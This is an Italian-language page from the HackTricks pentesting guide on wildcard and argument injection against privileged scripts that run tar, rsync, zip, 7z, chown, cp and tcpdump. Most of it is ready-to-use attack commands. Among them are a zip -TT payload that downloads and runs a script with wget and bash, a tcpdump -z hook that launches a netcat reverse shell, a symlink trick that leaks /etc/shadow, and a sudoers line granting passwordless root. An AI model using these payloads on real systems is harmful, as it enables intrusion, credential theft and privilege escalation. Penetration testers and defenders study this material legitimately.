# <span class="translation-source-anchor" id="wildcards-spare-tricks"></span>Scherzi con i caratteri jolly

{{#include ../../banners/hacktricks-training.md}}

> L’**iniezione di argomenti** tramite caratteri jolly (detta anche *glob*) si verifica quando uno script privilegiato esegue un binario Unix come `tar`, `chown`, `rsync`, `zip`, `7z`, … con un carattere jolly non racchiuso tra virgolette, come `*`.  
> Poiché la shell espande il carattere jolly **prima** di eseguire il binario, un utente malintenzionato che può creare file nella directory di lavoro può creare nomi di file che iniziano con `-`, in modo che vengano interpretati come **opzioni anziché dati**, iniettando di fatto flag arbitrari o persino comandi.<sup>[[6]](#references)</sup>
> Questa pagina raccoglie primitive utili e ricerche recenti fino al 2026.

Per individuare i processi privilegiati, consulta [cron e i timer di systemd](../processes-crontab-systemd-dbus/cron-and-systemd-timers.md). Per l’esposizione di rsync specifica dei demoni, consulta [pentesting di rsync](../../network-services-pentesting/873-pentesting-rsync.md).

## chown / chmod

È possibile **copiare il proprietario/gruppo o i bit dei permessi da un file di riferimento** abusando del flag `--reference` quando un nome di file che sembra un’opzione viene espanso da un carattere jolly.<sup>[[6]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
# attacker-controlled directory
touch -- .drf.php
chmod 777 -- .drf.php
touch -- "--reference=.drf.php"   # ← filename becomes an argument
```

Quando in seguito root esegue qualcosa come:

```bash
chown -R alice:alice *.php
chmod -R 644 *.php
```

L’argomento espanso `--reference=.drf.php` prevale sul proprietario/modalità espliciti, facendo sì che i file corrispondenti ereditino i metadati da `.drf.php` (e, con la configurazione sopra, rendendoli scrivibili dall’utente malintenzionato).<sup>[[6]](#references)</sup>

Esamina l’intero helper privilegiato, non solo la sua riga `chown`. Una modifica della proprietà può cancellare i bit set-user-ID o set-group-ID; [POSIX lascia indefinito il comportamento nel caso privilegiato](https://pubs.opengroup.org/onlinepubs/9699919799.2013edition/functions/chown.html). Un successivo `chmod` nello stesso processo può ripristinare quei bit sui file selezionati in precedenza, modificando l’esito. Verifica l’ordine effettivo dei comandi, la directory dei caratteri jolly scrivibile, il comportamento del file interessato e dei collegamenti, il proprietario e i permessi risultanti e se il mount rispetta set-user-ID, prima di considerare il caso un percorso verso l’esecuzione con privilegi. Se l’helper non è leggibile, questi passaggi restano sconosciuti.

*PoC e strumento*: [`wildpwn`](https://github.com/localh0t/wildpwn) (attacco combinato).<sup>[[7]](#references)</sup>
Vedi anche il classico articolo di DefenseCode per i dettagli.<sup>[[6]](#references)</sup>

---

## <span class="translation-source-anchor" id="gnu-cp-in-a-privileged-script"></span>GNU `cp` in uno script privilegiato

Esamina uno script eseguito da root che copia dalla directory di lavoro scelta da chi lo invoca usando un glob semplice, come `cp .version * /etc/app/staged/`, quando un utente con privilegi inferiori può creare file in quella directory. GNU `cp` può interpretare come un’opzione un nome di file che inizia con un trattino e che viene espanso da `*`. L’opzione `--preserve=mode` può mantenere i bit di modalità del file sorgente nella nuova copia, mentre `--target-directory` può modificare la destinazione della copia. Per verificare entrambi gli effetti occorre controllare il ramo esatto dello script, lo stato della destinazione, i privilegi effettivi, le regole del filesystem e il comportamento di GNU `cp`; il solo testo di una regola sudo o di uno script non dimostra un’escalation. Anteporre `./` agli operandi o terminare l’analisi delle opzioni con `--` impedisce questa interpretazione dei nomi che iniziano con un trattino in GNU `cp` ([FAQ di GNU Coreutils](https://www.gnu.org/software/coreutils/faq/coreutils-faq.html), [manuale di `cp`](https://www.gnu.org/software/coreutils/manual/html_node/cp-invocation.html)).

---

## tar

### GNU tar

Eseguire comandi arbitrari abusando della funzionalità **checkpoint** di GNU tar e delle azioni di checkpoint.<sup>[[10]](#references)</sup>

```bash
# attacker-controlled directory
echo 'echo pwned > /tmp/pwn' > shell.sh
chmod +x shell.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
```

Una volta che root esegue, per esempio, `tar -czf /root/backup.tgz *`, `shell.sh` viene eseguito come root.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="bsdtar--macos-compressor-override-caveat"></span>Nota sull’override del compressore di bsdtar / macOS

Il comando `tar` predefinito nelle versioni recenti di macOS (basato su `libarchive`) *non* fornisce l’interfaccia `--checkpoint` di GNU tar, ma bsdtar documenta **--use-compress-program** per selezionare un compressore esterno.<sup>[[11]](#references)</sup>

```bash
# macOS example
touch -- "--use-compress-program=sh"
```
Quando uno script con privilegi esegue `tar -cf backup.tar *`, questo seleziona `sh` tramite il `PATH` della vittima e bsdtar lo avvia come compressore.<sup>[[11]](#references)</sup> Ciò dimostra l’iniezione di opzioni, ma da solo non è un meccanismo affidabile per eseguire comandi arbitrari: un nome di file creato tramite wildcard non può contenere `/` e bsdtar fornisce dati dell’archivio, non un comando shell scelto dall’attaccante. L’esecuzione di codice richiede inoltre un eseguibile controllabile, risolto tramite `PATH`, oppure un altro canale di argomenti in grado di specificare un programma utile.

---

## rsync

`rsync` consente di sostituire la shell remota o il binario remoto tramite flag della riga di comando come `-e` e `--rsync-path`.<sup>[[12]](#references)</sup>

```bash
# attacker-controlled directory
touch -- "-e sh shell.sh"        # -e <cmd> => use <cmd> instead of ssh
```

Se in seguito root archivia la directory con `rsync -az * backup:/srv/`, il flag iniettato può avviare una shell tramite il meccanismo della shell remota.<sup>[[7]](#references)[[12]](#references)</sup>

*PoC*: [`wildpwn`](https://github.com/localh0t/wildpwn) (modalità `rsync`).

---

## 7-Zip / 7z / 7za

Anche quando lo script con privilegi antepone *per precauzione* `--` alla wildcard (per impedire l’interpretazione delle opzioni), l’interfaccia a riga di comando di 7-Zip accetta **file di elenchi di file** anteponendo `@` al nome del file. Combinando questo con un collegamento simbolico, è possibile *esfiltrare file arbitrari*.<sup>[[13]](#references)</sup>

```bash
# directory writable by low-priv user
cd /path/controlled
ln -s /etc/shadow   root.txt      # file we want to read
touch @root.txt                  # tells 7z to use root.txt as file list
```

Se root esegue qualcosa del tipo:

```bash
7za a /backup/`date +%F`.7z -t7z -snl -- *
```

7-Zip tenterà di leggere `root.txt` (→ `/etc/shadow`) come file di elenco e si arresterà, **stampandone il contenuto su stderr**.<sup>[[13]](#references)</sup>

Questo funziona anche con `-- *`, perché l’interfaccia a riga di comando di 7-Zip accetta esplicitamente sia i nomi di file normali sia `@listfiles` come input posizionali, quindi un nome di file letterale come `@root.txt` viene comunque trattato in modo speciale.<sup>[[13]](#references)</sup>

---

## zip

### <span class="translation-source-anchor" id="archive-name-injection-in-info-zip-zip--t"></span>Iniezione del nome dell’archivio in Info-ZIP `zip -T`

Esiste un sink distinto quando un wrapper con privilegi **verifica un archivio con nome scelto dall’attaccante** usando `zip -T`, anche se passa il nome come un unico argomento tra virgolette e non espande mai `*`. Le build Unix di Info-ZIP interessate interpolano il percorso dell’archivio nel comando usato per avviare il programma di verifica. I metacaratteri della shell nel **nome file** dell’archivio, non in una voce dell’archivio né in un’opzione `-TT` iniettata, possono quindi consentire l’esecuzione con l’identità del wrapper.<sup>[[19]](#references)[[20]](#references)</sup>

Verifica lo stato delle patch del pacchetto installato: Debian ha corretto il problema in `zip` 3.0-16 e le patch retroportate dai fornitori potrebbero corrispondere a una versione diversa. La build di `zip` per macOS non era interessata, secondo il rapporto originale.<sup>[[19]](#references)[[21]](#references)</sup>

In una directory di test temporanea, su una build interessata, questo test innocuo crea un archivio il cui nome letterale contiene sintassi della shell, quindi chiede a `zip -T` di verificarlo. Il file marcatore dimostra che il comando del programma di verifica è stato interpretato da una shell; **non** è necessario controllare il contenuto dell’archivio, oltre a crearne uno valido.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
printf 'test\n' > input.txt
zip "';id >marker;'.zip" input.txt
zip -T "';id >marker;'.zip"
cat marker
```

### <span class="translation-source-anchor" id="option-looking-member-filenames"></span>Nomi di file membro simili a opzioni

Esistono altre due primitive pratiche quando un'applicazione passa a `zip` nomi di file controllati dall'utente (tramite un carattere jolly oppure enumerando i nomi senza `--`). Richiedono di controllare gli argomenti passati come *membri* , anziché il percorso dell'archivio.<sup>[[2]](#references)[[3]](#references)</sup>

- RCE tramite hook di test: `-T` abilita «test dell'archivio» e `-TT <cmd>` sostituisce il programma di test con un programma arbitrario (forma estesa: `--unzip-command <cmd>`). Se puoi inserire nomi di file che iniziano con `-`, suddividi le opzioni tra nomi di file distinti, così l'analisi delle opzioni brevi funziona.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
# Attacker-controlled filenames (e.g., in an upload directory)
# 1) A file literally named: -T
# 2) A file named: -TT wget 10.10.14.17 -O s.sh; bash s.sh; echo x
# 3) Any benign file to include (e.g., data.pcap)
# When the privileged code runs: zip out.zip <files...>
# zip will execute: wget 10.10.14.17 -O s.sh; bash s.sh; echo x
```

Note
- NON provare a usare un singolo nome di file come `'-T -TT <cmd>'`: le opzioni brevi vengono analizzate carattere per carattere e il tentativo fallirà. Usa token separati, come mostrato.<sup>[[3]](#references)</sup>
- Se l'app rimuove le barre oblique dai nomi di file, scarica da un host/IP senza percorso (percorso predefinito `/index.html`) e salva in locale con `-O`, quindi esegui.<sup>[[3]](#references)</sup>
- Puoi eseguire il debug dell'analisi con `-sc` (mostra gli argv elaborati) oppure `-h2` (ulteriore guida) per capire come vengono interpretati i tuoi token.<sup>[[3]](#references)</sup>

Esempio (comportamento locale su zip 3.0).<sup>[[3]](#references)</sup>

```bash
zip test.zip -T '-TT wget 10.10.14.17/shell.sh' test.pcap    # fails to parse
zip test.zip -T '-TT wget 10.10.14.17 -O s.sh; bash s.sh' test.pcap  # runs wget + bash
```

- Esfiltrazione/perdita di dati: se il livello web riporta stdout/stderr di `zip` (caso comune con wrapper ingenui), opzioni iniettate come `--help` o gli errori dovuti a opzioni non valide compariranno nella risposta HTTP, confermando l'iniezione della riga di comando e agevolando la messa a punto del payload.<sup>[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="additional-option-injection-candidates"></span>Altri possibili vettori di iniezione di opzioni

Quando un wrapper con privilegi espande una directory scrivibile usando un carattere jolly, vale la pena verificare questi hook documentati per le opzioni.<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

| Binario | Opzione da sfruttare | Effetto |
| --- | --- | --- |
| `flock` | `-c <cmd>` | Passare una stringa di comando a una shell |
| `git`   | `-c core.sshCommand=<cmd>` | Usare `<cmd>` al posto di SSH per il fetch/push di Git |
| `scp`   | `-S <program>` | Usare un programma di connessione alternativo compatibile con SSH |

Queste primitive sono utili verifiche anche oltre ai classici *tar/rsync/zip* .

---

## <span class="translation-source-anchor" id="hunting-vulnerable-wrappers-and-jobs"></span>Individuare wrapper e processi vulnerabili

I recenti casi di studio e le indicazioni per il rilevamento mostrano che l'iniezione tramite caratteri jolly/argv non è più solo un problema di **cron + tar** .<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup> La stessa classe di bug continua a comparire in:

- funzionalità web che «scaricano tutto come zip/tar» dalle directory di caricamento controllate da un aggressore
- shell di debug di vendor/appliance che espongono un wrapper di **tcpdump** con campi per nome file/filtro controllati da un aggressore
- processi di backup o rotazione che eseguono `tar`, `rsync`, `7z`, `zip`, `chown` o `chmod` su directory scrivibili

Comandi utili per il triage (l'invocazione di `pspy` usa le opzioni documentate per gli eventi di processo/file e per l'intervallo).<sup>[[14]](#references)</sup>

```bash
# Hunt for interesting binaries fed with globs or positional user data
rg -n --hidden --follow \
  '(tar|bsdtar|rsync|zip|7z|7za|chown|chmod|tcpdump).*(\*|\$@|\$\*)' \
  /etc /opt /usr/local /srv 2>/dev/null

# Watch real argv during cron/systemd execution
pspy64 -pf -i 1000 | rg 'tar|rsync|zip|7z|tcpdump|chown|chmod'

# Sudoers rules that constrain one argument but still allow extra flags
sudo -l
rg -n 'tcpdump|zip|tar|rsync' /etc/sudoers /etc/sudoers.d 2>/dev/null
```

Euristiche rapide:

- `-- *` è una buona soluzione per molti strumenti GNU, ma **non** per `7z`/`7za`, perché `@listfiles` vengono analizzati separatamente.<sup>[[13]](#references)</sup>
- Per `zip`, cerca wrapper che enumerino direttamente nomi di file controllati dall'utente: la suddivisione delle opzioni brevi (`-T` + `-TT <cmd>`) funziona anche senza un glob della shell.<sup>[[2]](#references)[[3]](#references)</sup>
- Per `tcpdump`, presta particolare attenzione ai wrapper che ti permettono di controllare gli **nomi dei file di output**, le **impostazioni di rotazione** o gli argomenti di **riproduzione dei file di cattura** .<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="tcpdump-rotation-hooks--g-w-z-rce-via-argv-injection-in-wrappers"></span>Hook di rotazione di tcpdump (-G/-W/-z): RCE tramite iniezione di argv nei wrapper

Quando una shell ristretta o un wrapper del fornitore crea la riga di comando di `tcpdump` concatenando campi controllati dall'utente (ad esempio, un parametro «nome file») senza una corretta quotatura o convalida, puoi inserire di nascosto flag aggiuntivi di `tcpdump`. La combinazione di `-G` (rotazione basata sul tempo), `-W` (limite al numero di file) e `-z <cmd>` (comando post-rotazione) consente l'esecuzione di comandi arbitrari con i privilegi dell'utente che esegue tcpdump (spesso root sugli appliance).<sup>[[1]](#references)[[4]](#references)[[18]](#references)</sup>

Preconditions:

- Puoi influenzare `argv` passato a `tcpdump` (ad esempio, tramite un wrapper come `/debug/tcpdump --filter=... --file-name=<HERE>`).<sup>[[4]](#references)[[18]](#references)</sup>
- Il wrapper non ripulisce gli spazi né i token che iniziano con `-` nel campo del nome file.<sup>[[4]](#references)</sup>

PoC classico (esegue uno script di shell inversa da un percorso scrivibile).<sup>[[4]](#references)[[18]](#references)</sup>

```sh
# Reverse shell payload saved on the device (e.g., USB, tmpfs)
cat > /mnt/disk1_1/rce.sh <<'EOF'
#!/bin/sh
rm -f /tmp/f; mknod /tmp/f p; cat /tmp/f|/bin/sh -i 2>&1|nc 192.0.2.10 4444 >/tmp/f
EOF
chmod +x /mnt/disk1_1/rce.sh

# Inject additional tcpdump flags via the unsafe "file name" field
/debug/tcpdump --filter="udp port 1234" \
  --file-name="test -i any -W 1 -G 1 -z /mnt/disk1_1/rce.sh"

# On the attacker host
nc -6 -lvnp 4444 &
# Then send any packet that matches the BPF to force a rotation
printf x | nc -u -6 [victim_ipv6] 1234
```

Details:

- `-G 1` ruota ogni secondo e `-W 1` si ferma dopo un file ruotato; la cattura deve ricevere un pacchetto corrispondente prima della rotazione.<sup>[[18]](#references)</sup>
- `-z <cmd>` esegue il comando post-rotazione una volta per ogni rotazione e passa come argomento il percorso del file di salvataggio chiuso; assicurati che la gestione degli argomenti dello script/interprete sia compatibile con il tuo payload.<sup>[[18]](#references)</sup>

Varianti senza supporti rimovibili:

- Se disponi di un altro meccanismo per scrivere file (ad esempio, un wrapper di comandi separato che consente il reindirizzamento dell'output), inserisci lo script in un percorso noto e attiva `-z /path/script.sh`; se necessario, fai in modo che lo script richiami direttamente `/bin/sh`.<sup>[[18]](#references)</sup>
- Se un wrapper del fornitore ti consente di scegliere il percorso di rotazione, verifica il controllo del percorso solo insieme a un comando post-rotazione che interpreta il suo argomento relativo al file di salvataggio; il solo controllo del percorso non esegue il contenuto dei file.<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="sudoers-tcpdump-with-wildcardsadditional-args--arbitrary-writeread-and-root"></span>sudoers: tcpdump con caratteri jolly/argomenti aggiuntivi → scrittura/lettura arbitrarie e accesso root

Esempio di anti-pattern in sudoers:<sup>[[3]](#references)</sup>

```text
(ALL : ALL) NOPASSWD: /usr/bin/tcpdump -c10 -w/var/cache/captures/*/<GUID-PATTERN> -F/var/cache/captures/filter.<GUID-PATTERN>
```

La regola lascia disponibili diverse opzioni previste dall'analizzatore documentato di tcpdump:<sup>[[3]](#references)[[18]](#references)</sup>
- Il glob `*` e i pattern permissivi vincolano solo il primo argomento `-w`. `tcpdump` accetta più opzioni `-w`; prevale l'ultima.<sup>[[3]](#references)[[18]](#references)</sup>
- La regola non vincola le altre opzioni, quindi sono consentite `-Z`, `-r`, `-V` e così via.<sup>[[3]](#references)[[18]](#references)</sup>

I meccanismi rilevanti sono documentati qui sotto.<sup>[[3]](#references)[[18]](#references)</sup>
- Sovrascrivi il percorso di destinazione con un secondo `-w` (il primo serve solo a soddisfare sudoers).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ \
  -w /dev/shm/out.pcap \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Usa il path traversal nel primo `-w` per uscire dall'albero di directory vincolato.<sup>[[3]](#references)</sup>

```bash
sudo tcpdump -c10 \
  -w/var/cache/captures/a/../../../../dev/shm/out \
  -F/var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Forza la proprietà dell'output con `-Z root` (crea file di proprietà di root in qualsiasi percorso).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -w /dev/shm/root-owned \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Scrittura strutturata PCAP riproducendo una cattura creata ad hoc tramite `-r`. L'output di `-w` include intestazioni PCAP binarie, quindi **non** consente una scrittura generica di byte arbitrari esatti. Un programma che legge testo, come sudoers, potrebbe comunque accettare una riga di payload successiva pur avendo rifiutato l'intestazione come sintassi non valida; verifica il comportamento del programma prima di affidarti alla scrittura.<sup>[[3]](#references)[[18]](#references)</sup>

<details>
<summary>Riprodurre un PCAP con una riga sudoers incorporata</summary>

```bash
# On attacker box: craft a UDP packet stream that carries the target line
printf '\n\nfritz ALL=(ALL:ALL) NOPASSWD: ALL\n' > sudoers
sudo tcpdump -w sudoers.pcap -c10 -i lo -A udp port 9001 &
cat sudoers | nc -u 127.0.0.1 9001; kill %1

# On victim (sudoers rule allows tcpdump as above)
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -r sudoers.pcap -w /etc/sudoers.d/1111-aaaa \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
# The output begins with PCAP bytes; validate the target parser before using it.
```

</details>

- Lettura arbitraria di file/fuga di segreti con `-V <file>` (interpreta un elenco di file di salvataggio). Le diagnostiche di errore spesso riportano le righe, rivelandone il contenuto.<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -V /root/root.txt \
  -w /tmp/dummy \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

---



## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [GTFOBins - tcpdump](https://gtfobins.github.io/gtfobins/tcpdump/)
- [2] [GTFOBins - zip](https://gtfobins.github.io/gtfobins/zip/)
- [3] [0xdf - HTB Dump: iniezione di argomenti di Zip per RCE + escalation di privilegi tramite configurazione errata di tcpdump con sudo](https://0xdf.gitlab.io/2025/11/04/htb-dump.html)
- [4] [FiberGateway GR241AG - Catena di exploit completa](https://r0ny.net/FiberGateway-GR241AG-Full-Exploit-Chain/)
- [5] [Elastic - Rilevato potenziale accesso alla shell tramite iniezione con caratteri jolly](https://www.elastic.co/guide/en/security/current/prebuilt-rule-8-19-20-potential-shell-via-wildcard-injection-detected.html)
- [6] [Ritorno al futuro: i caratteri jolly di Unix scatenati (DefenseCode)](https://www.exploit-db.com/papers/33930)
- [7] [wildpwn](https://github.com/localh0t/wildpwn)
- [8] [Invocazione di `chown` di GNU Coreutils](https://www.gnu.org/software/coreutils/manual/html_node/chown-invocation.html)
- [9] [Invocazione di `chmod` di GNU Coreutils](https://www.gnu.org/software/coreutils/manual/html_node/chmod-invocation.html)
- [10] [Checkpoint di GNU tar](https://www.gnu.org/software/tar/manual/html_section/checkpoints.html)
- [11] [Manuale di bsdtar(1)](https://man.freebsd.org/cgi/man.cgi?query=bsdtar&sektion=1)
- [12] [Manuale di rsync(1)](https://download.samba.org/pub/rsync/rsync.1)
- [13] [Sintassi della riga di comando di 7-Zip](https://7-zip.opensource.jp/chm/cmdline/syntax.htm)
- [14] [pspy](https://github.com/DominicBreuker/pspy)
- [15] [Manuale di flock(1)](https://kernel.googlesource.com/pub/scm/utils/util-linux/util-linux/+/refs/tags/v2.41.1/sys-utils/flock.1.adoc)
- [16] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [17] [Manuale di `scp` di OpenBSD](https://man.openbsd.org/scp)
- [18] [Manuale di tcpdump(8)](https://man7.org/linux/man-pages/man8/tcpdump.8.html)
- [19] [Harry Sintonen - Iniezione di comandi tramite l'opzione test di Info-ZIP](https://sintonen.fi/advisories/infozip-test-option-command-injection.txt)
- [20] [oss-security - Divulgazione dell'iniezione di comandi tramite l'opzione test di Info-ZIP](https://www.openwall.com/lists/oss-security/2026/08/14/1)
- [21] [Debian - correzione dell’injection di comandi in Info-ZIP](https://sources.debian.org/data/main/z/zip/3.0-16/debian/patches/fix-command-injection.patch)
{{#include ../../banners/hacktricks-training.md}}
